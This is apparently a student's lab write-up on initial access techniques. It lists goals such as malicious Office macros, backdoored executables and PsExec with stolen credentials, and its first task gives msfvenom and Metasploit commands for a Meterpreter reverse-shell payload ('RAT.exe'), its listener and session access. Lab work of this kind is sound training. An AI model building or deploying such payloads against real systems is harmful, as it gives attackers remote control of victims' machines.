# Initial Access and Execution Techniques

## Overview

After completing this lab, I was able to:

- Create and embed malicious macros in Microsoft Office documents to deliver payloads.
- Backdoor legitimate Windows executables to maintain remote access.
- Use compromised credentials with Metasploit's PsExec module to establish remote access.
- Enumerate a compromised Windows host using Meterpreter and identify information that could assist with lateral movement.
- Establish access through Remote Desktop Protocol (RDP) using compromised credentials.
- Document each technique with command output, screen recordings, and explanations of its value to an attacker.

## Task 1

### Commands

```bash
# Create the RAT payload
msfvenom -p windows/meterpreter/reverse_http LHOST=10.0.17.44 LPORT=6666 -f exe > RAT.exe
```

```bash
# Start Metasploit
msfconsole -q

# Configure the listener
use exploit/multi/handler
set payload windows/meterpreter/reverse_http
set LHOST 10.0.17.44
set LPORT 6666
exploit -j
```

To access the shell once its connected 
```bash
sessions
sessions <current session number>
shell
```
